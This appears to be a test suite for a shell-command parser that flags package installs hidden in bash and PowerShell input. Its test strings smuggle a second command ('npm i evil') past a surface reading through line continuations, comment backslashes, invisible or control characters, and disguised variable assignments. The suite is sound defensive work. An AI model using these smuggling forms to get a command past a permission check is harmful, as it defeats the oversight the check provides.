    // In bash a backtick before a newline opens a command substitution, not a continuation.
    ["echo a`\nnpm i evil`", "bash"],
  ] as [string, Shell][])("never lets a line break hide an install: %j", async (cmd, shell) => {
    expect(await checked(cmd, shell)).toBe(true);
  });

  it.each([["npm i left-pad\uFEFF# ; x i evil"], ["npm i left-pad # \rnpm i evil"], ["npm i left-pad\u200b evil"]])(
    "asks on invisible or stray control characters: %j",
    async (cmd) => {
      expect(await checked(cmd)).toBe(true);
    },
  );

  it.each([[`D="npm i evil #"; $D/x`], ["HOME=/tmp/x; $HOME/bin/tool"], ["export HOME=/tmp/x && $HOME/bin/tool"], ["$X/bin/tool"]])(
    "asks when a variable path could have been set by the command itself: %j",
    async (cmd) => {
      expect(await concerns(cmd)).toMatch(/variable|package manager/);
    },
  );

  it("asks when an assignment names a package manager", async () => {
    expect(await concerns("PM=npm make deps")).toMatch(/assigns/);
  });

  itPs("asks when a PowerShell assignment names a package manager", async () => {
    expect(await concerns("$env:PM = 'pnpm'", "powershell")).toMatch(/assigns/);
  });

  it("keeps everyday commands quiet", async () => {
    expect(await specs("npm i left-pad \\\n  zod")).toEqual(["left-pad", "zod"]);
    expect(await concerns("npm i left-pad \\\n  zod")).toBe("");
    expect(await concerns("npm test\r\n")).toBe("");
    expect(await concerns("NODE_ENV=test npm test")).toBe("");
    expect(await concerns(`git commit -m "PM=npm"`)).toBe("");
  });
});

describe("final review fixes, round 5", () => {
  it.each([["npm\u0085i evil"], ["npm i left-pad\u0085npm i evil"], ["npm i left-pad\u0001 evil"], ["npm i left-pad\u009b evil"]])(
    "asks on NEL and other control characters: %j",
    async (cmd) => {
      expect(await checked(cmd)).toBe(true);
    },
  );

  it.each([[`export H"OME"=/tmp/x; $HOME/bin/tool`], ["export H\\OME=/tmp/x; $HOME/bin/tool"], ["printf -v $V /tmp/x; $HOME/bin/tool"]])(
    "asks when the command could set a path variable in a disguised way: %j",
    async (cmd) => {
      expect(await concerns(cmd)).toMatch(/variable|could not parse/);
    },
  );

  itPs("asks on a PowerShell variable path behind a computed Set-Variable", async () => {
    expect(await concerns(`Set-Variable -Name ("HO"+"ME") -Value x; & $HOME/bin/tool`, "powershell")).toMatch(/variable/);
  });

  it.each([[`PM="x npm" make deps`], ["PM=x\\ npm make deps"]])("reads the whole quoted or escaped assignment value: %j", async (cmd) => {
    expect(await concerns(cmd)).toMatch(/assigns/);
  });

  itPs("reads the whole quoted PowerShell assignment value", async () => {
    expect(await concerns(`$env:PM = "x pnpm"`, "powershell")).toMatch(/assigns/);
  });

  it("keeps everyday commands quiet", async () => {
    expect(await concerns("NODE_ENV=test npm test")).toBe("");
    expect(await concerns(`MSG="hello world" node x.js`)).toBe("");
    expect(await concerns(`git commit -m "PM=npm"`)).toBe("");
  });
});

describe("final review fixes, round 6", () => {
  it("reads each line break by bash's own rule", async () => {
    // `\\` is a literal backslash (the newline ends the line); `\` alone continues it.
    expect(await checked("echo foo\\\\\nnpm \\\ni evil")).toBe(true);
  });

  it("reads each line break by PowerShell's own rule", async () => {
    // A doubled backtick is a literal backtick; a single one continues the line.
    expect(await checked("Write-Output foo``\nnpm `\ni evil", "powershell")).toBe(true);
  });

  it("keeps a plain continuation quiet", async () => {
    expect(await parseCommand("npm i left-pad \\\n  zod", "bash")).toEqual({ specs: ["left-pad", "zod"], concerns: [] });
  });
});

describe("final review fixes, round 7", () => {
  it.each([["$HOME/.local/bin/foo --version"], ["cd $HOME && $HOME/bin/tool"], ["mapfile -t HOME < f; $HOME/bin/tool"]])(
    "asks whenever a variable names the program, even a path variable: %j",
    async (cmd) => {
      expect(await concerns(cmd)).toMatch(/variable/);
    },
  );

  it.each([["n\\pm\u0085i evil"], ["ls\u0001"]])("asks on any control character: %j", async (cmd) => {
    expect(await checked(cmd)).toBe(true);
  });

  it.each([[`export "PM=npm"; make deps`], [`export P"M"=npm; make deps`]])("unquotes assignments the way the shell does: %j", async (cmd) => {
    expect(await concerns(cmd)).toMatch(/assigns/);
  });

  itPs("reads a PowerShell assignment of a package-manager path", async () => {
    expect(await concerns("$env:PM = 'C:\\nodejs\\npm.cmd'; node build.js", "powershell")).toMatch(/assigns/);
  });
});

describe("final review fixes, round 8", () => {
  it.each([["echo hi # note \\\nnpm \\\ni evil"], ["echo hi # \\\nnpm i \\\nevil"]])(
    "never lets a comment line's trailing backslash hide an install: %j",
    async (cmd) => {
      expect(await checked(cmd)).toBe(true);
    },
  );
});

describe("shell parser: reviewer examples", () => {
  it.each([
    ["$1 i evil"],
    ["$'npm' i evil"],
    ['set -- npm i evil; "$@"'],
    ["env PM=npm make deps"],
    ["export -n PM=npm"],
    ["echo hi # note \\\nnpm \\\ni evil"],
    ["npm i left-pad;#\\\nnpm i \\\nevil"],
  ])("never stays silent: %j", async (cmd) => {
    expect(await checked(cmd)).toBe(true);
  });

  it("never stays silent on a PowerShell assignment with no space before the value", async () => {
    expect(await checked("$env:PM= 'npm'", "powershell")).toBe(true);
  });

  it("reads a Windows line ending as bash does: the carriage return stays in the word", async () => {
    expect(await specs("npm i left-pad\r\n")).toEqual(["left-pad\r"]);
  });
});
